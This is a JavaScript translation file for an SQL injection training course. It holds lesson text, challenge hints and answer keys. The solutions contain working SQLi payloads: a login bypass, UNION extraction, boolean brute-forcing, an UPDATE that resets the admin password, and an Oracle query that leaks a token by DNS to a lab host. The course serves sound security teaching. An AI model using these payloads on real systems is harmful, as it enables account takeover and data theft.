/* Traducción al inglés de los textos que en su sesión están solo en español. Misma forma que el original; null deja el valor como está. */
import { L } from '../util.js';

export function bilingue(o, en) {
  for (const [k, v] of Object.entries(en)) {
    if (v == null) continue;
    if (typeof v === 'string') o[k] = L(o[k], v); else bilingue(o[k], v);
  }
  return o;
}
const NV = 'Not vulnerable', TEC = [[null, NV], [null, 'Error-based SQLi'], [null, 'Boolean-based SQLi (blind)'], [null, 'Time-based SQLi (blind)']];
const par = (n, r) => [null, `Parameter ${n} of ${r}`];

export const EN_S01 = {
  title: 'Detection: finding the injection', goal: 'Learn to locate SQLi as in an audit: input map, behaviour tests, code review and ruling out false positives.',
  theory: [
    'SQL injection appears when data controlled by the user is concatenated into a query. The HTML alone almost never proves it: you detect it through the application\'s behaviour or by reading the code.',
    'Reconnaissance: list every input (GET, POST, JSON, hidden fields, cookies and headers such as User-Agent or Referer). Then test each one with three signals: a quote (error?), a true condition against a false one (AND 1=1 / AND 1=2: does the content change?) and a controlled delay (does it take longer?).',
    'Beware of false positives: type validation, a prepared statement, a WAF that delays, an integer cast or the echo of your own text can all imitate injection. Confirm with two independent tests and keep the evidence (request and response) in the report.',
  ],
  steps: ['List inputs: GET, POST, JSON, hidden, cookies, headers', 'Try a single and a double quote in each input and note errors', 'Compare a true condition with a false one (length and content)', 'Try a controlled delay and compare it with a zero delay', 'Identify the engine (error messages, functions, comments)', 'Rule out false positives with a second independent test', 'Review the source code if available (concatenation, ORDER BY, second order)', 'Document the evidence: request, response and risk'],
  ch: [{
    t: 'Attack surface inventory', brief: 'Before injecting anything you need to know where data can enter. Walk the site and note every vector: URL parameters, form fields (hidden ones too), cookies and headers the page uses.',
    goal: { u: 'List at least 6 of the 8 visible vectors (GET, POST and JSON) as "METHOD name", one per line.', r: 'List the 5 hidden vectors (hidden field, cookie and headers the server reflects) and at least 8 in total, without inventing any.' },
    hints: ['Look at the source of each page: <input type="hidden"> fields also travel to the server and can also be tampered with.', 'Cookies and headers do not show in the form. The /visitas page displays data taken from your browser\'s headers: try it.', 'Format: GET q, POST username, COOKIE lang, HEADER user-agent. An invented vector counts against you.'],
    why: 'Injection is only possible where user-controlled data reaches a query. The input inventory is the first step of WSTG-INPV-05: GET/POST parameters, JSON, hidden fields, cookies and headers (User-Agent, Referer, X-Forwarded-For) that the application logs or looks up in the database.',
    fix: 'Treat every input as untrusted, wherever it comes from: parameterise all queries, including those for visit logs, cookie preferences and headers.',
    code: { u: '// Site pages\n/catalogo?cat=..&page=..   (GET)\n/buscar?q=..              (GET)\n/login                    (POST username, password)\n/contacto                 (POST email, message)\n/api/stock?sku=..         (GET → JSON)', r: '// What the form does not show\n<input type="hidden" name="csrf_token">\n<input type="hidden" name="redirect">\nCookie: lang=es\nUser-Agent / Referer  →  /visitas' },
    ref: { r: 'POST csrf_token\nPOST redirect\nCOOKIE lang\nHEADER user-agent\nHEADER referer\n(+ the visible ones)' }, report: { label: 'Your vector inventory (one per line: METHOD name)' },
  }, {
    t: 'Detection by behaviour', brief: 'Five pages of a library receive data from you. Only some are broken. Test them with the Repeater: quote and error, true against false condition, and time. Then submit a report with a verdict for each.',
    goal: { u: 'Classify the 5 pages correctly: vulnerable (and with which technique) or not vulnerable.', r: 'Classify the 7 pages correctly, including a cookie and a JSON body.' },
    hints: ['For each parameter, send three things: a quote (error?), "AND 1=1" against "AND 1=2" (does the response change?) and a delay (does it take longer?). Compare length and time.', 'If the server validates the format (digits only) or uses prepared statements, the quote breaks nothing. If a page always takes the same time, the delay does not depend on your input.', 'Cookies and JSON bodies are also tested in the Repeater: edit the Cookie header or the body and send.'],
    why: 'Detecting an injection means testing hypotheses against the application\'s behaviour: the database error, a change of content or length between a true and a false condition, or a delay you control. No single signal is enough: repeat it and vary the input.',
    fix: 'Parameterise every query. Validating the type (digits only) is a good complement, but it does not replace parameterisation.',
    code: { u: '// /autor?id=            numeric, no quotes, hidden errors\n$r = mysqli_query($db, "SELECT name, country FROM authors WHERE id = " . $_GET[\'id\']);\n// /libro?isbn=          validated with regex ^[0-9-]{10,17}$\n// /buscar?q=            prepared statement\n// /lento?x=             always +2.4 s (rate limiter)\n// /resenas?libro=       quoted, errors visible', r: '// u + /preferencias (tema cookie, SLEEP)\n// + /api/precio (JSON {"sku":…}, boolean)' },
    ref: { u: '/autor?id=1 AND 1=1  vs  1 AND 1=2 → different length: boolean.\n/resenas?libro=x\' → MySQL error: error.\n/libro, /buscar and /lento: not vulnerable.', r: 'Cookie tema=claro\' AND SLEEP(3)-- - → time.\nPOST /api/precio {"sku":"1 AND 1=2"} → boolean.' },
    report: { label: 'Findings report', options: [...TEC, [null, 'UNION-based SQLi']], rows: { u: [par('id', '/autor'), par('isbn', '/libro'), par('q', '/buscar'), par('x', '/lento'), par('libro', '/resenas')], r: [par('id', '/autor'), par('isbn', '/libro'), par('q', '/buscar'), par('x', '/lento'), par('libro', '/resenas'), [null, 'Cookie "tema" of /preferencias'], [null, 'Field "sku" of POST /api/precio']] } },
  }, {
    t: 'False positives: looks vulnerable, is not', brief: 'A good report has few false positives. Six pages of a support portal give suspicious signals: errors, delays, length differences. Only one is really broken. Tell them apart and justify each verdict.',
    goal: { u: 'Get the verdict right (vulnerable or not) on all 6 pages.', r: 'Get both the verdict and the exact reason right on all 6 pages.' },
    hints: ['Ask yourself: does the signal depend on my input reaching a SQL query? A validation error, an echo or a constant delay do not prove it.', 'Try "1 AND 1=2" against "1": if the response is identical to the original value, the server is casting to integer. Try "SLEEP(0)" against "SLEEP(5)": if both take the same, the delay is not from the database.', 'A length difference caused by your own reflected text is not a content difference: compare the content, not just the length.'],
    why: 'An isolated signal is not proof. A 500 can be validation; a delay can come from a WAF or a rate limiter; a length difference can be the echo of your input. Injection is confirmed when you control the result: the same true/false condition or the same parameterised delay changes the response repeatably.',
    fix: 'In an audit, always confirm with two independent tests (for example, boolean and time) before reporting, and document the evidence with request and response.',
    code: { u: '/ticket?id=      validates ^\\d+$ and answers 400 otherwise\n/buscar?q=       prepared statement (LIKE ?)\n/estado?id=      $id = (int)$_GET[\'id\']\n/informe?id=     the WAF delays 5 s when it sees "sleep"\n/producto?id=    concatenated, errors visible\n/descarga?file=  reflects the name and queries nothing', r: '// Same pages, same exact reasons' },
    ref: { u: 'Only /producto?id= is vulnerable (visible error).', r: 'ticket=val, buscar=prep, estado=int, informe=waf, producto=err, descarga=echo.' },
    report: { label: 'Verdict per page', options: [[null, `${NV}: type validation`], [null, `${NV}: parameterised query`], [null, `${NV}: integer cast`], [null, `${NV}: WAF delay (runs no SQL)`], [null, `${NV}: just echoes the value`], [null, 'Vulnerable: visible SQL error'], [null, 'Vulnerable: boolean']], rows: { u: [par('id', '/ticket'), par('q', '/buscar'), par('id', '/estado'), par('id', '/informe'), par('id', '/producto'), par('file', '/descarga')] } },
  }, {
    t: 'Code review: where is the injection?', brief: 'In an audit with source access, detection is faster and more reliable. Review six backend snippets: say which are vulnerable and point to the guilty line.',
    goal: { u: 'Classify the 6 snippets and mark the vulnerable line in each one that is.', r: 'Six subtler snippets: dynamic ORDER BY, misused PreparedStatement, library escaping, integer cast and second order.' },
    hints: ['Look for the place where user data joins the SQL string before reaching the engine: "+", f-strings, ".", "%" or interpolation.', 'A parameterised query separates statement from values. Column names and ORDER BY do not accept placeholders.', 'Casting to integer or escaping with the right connector function may be enough. Prepare the statement before joining any data, not after.'],
    why: 'Code review is the fastest way to confirm injection: any path of the data from request to SQL string without parameters is a finding. False negatives come from trusting the API name (PreparedStatement, raw, escape) instead of reading how the query is built.',
    fix: 'Always parameterise. For identifiers (columns, ORDER BY), use an allowlist. Do not concatenate even data that comes from your own database.',
    ref: { u: 'Vulnerable: 1, 3 and 5.', r: 'Vulnerable: 1 (ORDER BY), 2 (concatenates before preparing), 5 (raw with %) and 6 (second order).' },
    report: { snippets: { r: [null, null, null, null, null, { lang: 'PHP (second order)' }] } },
  }],
};

export const EN_A01 = {
  title: 'Orión intranet (black box)', goal: 'Audit an intranet without seeing the code: decide which inputs are injectable and which technique detects them, following WSTG-INPV-05.',
  brief: 'Scope: intranet.lab (MySQL). Eight inputs across GET, POST, cookie, header and JSON. Use the browser and the Repeater. Rules of engagement: detection only, no extraction of real data.',
  steps: ['Map the site and list the eight inputs (GET, POST, cookie, header, JSON)', 'Baseline: save the normal response of each input (status, length, time)', 'Single quote in each input: visible error?', 'Boolean pair AND 1=1 / AND 1=2: does the content change?', 'Controlled delay (SLEEP) against zero delay', 'Rule out false positives (validation, prepared statements, constant time)', 'Write the report: input, technique, evidence and risk', 'Propose the fix: parameterise and validate'],
  ch: [{
    t: 'Orión intranet report', brief: 'Submit a verdict for the eight inputs. Five are vulnerable, through different techniques.',
    goal: { u: 'Get at least 6 of the 8 inputs right.', r: 'Get all 8 right with the exact technique.' },
    hints: ['Start with the baseline: save the length and time of each normal response.', 'Cookies and headers are edited in the Repeater. JSON is edited in the body and sent again.', 'Delays only count if they change with the value: compare SLEEP(3) with SLEEP(0).'],
    why: 'A black-box audit combines coverage (every input) with evidence (two independent tests per finding).', fix: 'Parameterised queries for all eight inputs; where the data comes from changes nothing.',
    ref: { u: 'Vulnerable: empleado (bool), documento (error), idioma cookie (time), User-Agent (time), JSON dept (bool).', r: 'Verdicts: bool, no, error, no, time, time, bool, no.' },
    report: { label: 'Audit report', options: TEC, rows: { u: [[null, 'GET id in /empleado'], [null, 'GET q in /buscar'], [null, 'GET ref in /documento'], [null, 'POST usuario in /login'], [null, 'Cookie "idioma" (/panel)'], ['User-Agent header', 'User-Agent header (/inicio)'], [null, 'JSON "dept" in POST /api/depto'], [null, 'GET mes in /informe']] } },
  }],
};

/* Soluciones y apuntes con prosa, por reto */
export const EN_NOTAS = {
  's02-acceso': { ref: { r: "usuario = x\nclave   = ' OR login='admin\n\n→ WHERE login='x' AND clave='' OR login='admin'\n  (AND first, OR later: only the admin row matches)" } },
  's02-columnas': { ref: { u: "cat=' ORDER BY 3-- -   → fine\ncat=' ORDER BY 4-- -   → error: there are 3 columns\ncat=' UNION SELECT 1,valor,3 FROM secretos-- -" } },
  's04-booleana': { ref: { u: "nombre=admin' AND SUBSTRING(clave,1,1)='a'-- -\nIntruder → cluster bomb mode: SUBSTRING(clave,§1§,1)='§a§'\n  payload 1: numbers 1-6 · payload 2: a-z0-9 · grep “ocupado”" } },
  's05-mssql': { code: { u: "// Asynchronous queue: the result never returns to the site\ncola.Add(\"SELECT estado FROM envios WHERE cod = '\" + cod + \"'\");\nreturn \"Código registrado\";", r: '// Same, but llaves.token is 90 characters long' } },
  's05-oracle': { ref: { r: "loc='||(SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT RAWTOHEX(token) FROM llaves)||'.oast.lab') FROM dual)||'\nDecoder → from hexadecimal to text" } },
  's05-canales': { ref: { u: 'SQL Server → xp_dirtree · Oracle → UTL_* · MySQL on Windows → UNC · PostgreSQL → COPY … TO PROGRAM', r: 'Unprivileged PostgreSQL → none · MySQL on Linux → none · SQL Server as public → xp_dirtree · Oracle without ACL → none · PostgreSQL with pg_execute_server_program → COPY · MySQL on Windows with FILE → UNC' } },
  's06-intruder': { ref: { r: "usuario=admin · clave='-'\n→ login='admin' AND clave=''-''   (clave=0, and 'T9!…' is worth 0)" } },
  's06-triaje': { ref: { u: 'Real: /poliza (boolean) and /agente (error).', r: 'poliza=confirmed · oficina=integer cast · simulador=always slow · siniestro=validation · agente=confirmed · ayuda=echo' }, code: { u: '# Scanner alerts\n1. GET  /poliza?id=     different response with AND 1=2\n2. GET  /oficina?id=    accepts "1 AND 1=1" without error\n3. GET  /simulador?x=   took 5.0 s with SLEEP(5)\n4. GET  /siniestro?n=   error 500 when sending a quote\n5. GET  /agente?nif=    SQL error in the response\n6. GET  /ayuda?tema=    length changes with the payload', r: '# The same alerts: now with a reason' } },
  's08-update': { ref: { r: "correo=x', correo=correo, clave='nueva-77' WHERE login='admin'-- -\nThen: /acceso with admin / nueva-77" } },
  's09-parche': { ref: { u: 'SELECT titulo, precio FROM libros WHERE categoria = ? AND publicado = 1\nParameters: cat', r: 'SELECT titulo, precio FROM libros WHERE titulo LIKE ? AND publicado = 1 ORDER BY {orden}\nParameters: %{q}%\nAllowlist for orden: titulo, precio' }, code: { u: '{cat}   is concatenated (dangerous)\n?       is bound to parameter no. 1, 2…\n\nParameters: names separated by commas\n  cat', r: '{x}     is concatenated… unless it has an allowlist\n?       is bound\n\nParameters accept surrounding text:\n  %{q}%' } },
  's09-arreglos': { ref: { u: 'Still vulnerable: 1 (line 2), 3 (line 2) and 5 (line 1).', r: 'Still vulnerable: 1 (line 2), 4 (line 1) and 6 (line 3).' } },
  's09-privilegios': { ref: { u: 'Payroll read → limited SELECT · password in an error → generic errors · /etc/passwd → FILE · clear-text passwords → hash', r: 'Role changed → column grant · xp_cmdshell → disable · DNS → filter egress · pg_sleep → timeout · another database → limited SELECT · cracked MD5 → slow hash' } },
  's09-registros': { ref: { u: '192.0.2.88 · id · 1=1 and 1=2 give different sizes · yes, 48,211 bytes', r: '08:15:10 · time-based blind · double encoding · .40 and .77 · first character b · fix and rotate' } },
};
